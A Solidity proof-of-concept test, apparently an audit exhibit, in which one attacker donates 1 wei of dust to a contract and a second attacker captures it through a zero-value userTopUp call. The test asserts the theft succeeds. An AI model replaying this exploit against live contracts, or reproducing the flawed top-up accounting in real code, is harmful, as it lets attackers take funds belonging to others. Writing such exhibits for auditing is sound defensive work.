// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9117_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Setup: enable payment token and set create cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address attacker = address(0xA11CE);
        address attacker2 = address(0xB0B);
        _attacker(attacker);
        _attacker(attacker2);

        // Attacker obtains 1 wei and donates dust to blueprint
        mockToken.mint(attacker, 1);
        vm.prank(attacker);
        mockToken.transfer(address(blueprint), 1);

        // Second attacker attempts zero-value top-up to capture dust
        vm.prank(attacker2);
        blueprint.userTopUp(address(mockToken), 0);

        // Harmful outcome: dust credited to attacker2
        uint256 credited = blueprint.userTopUpMp(attacker2, address(mockToken));
        assertGt(credited, 0, "dust not credited to attacker");
    }
}
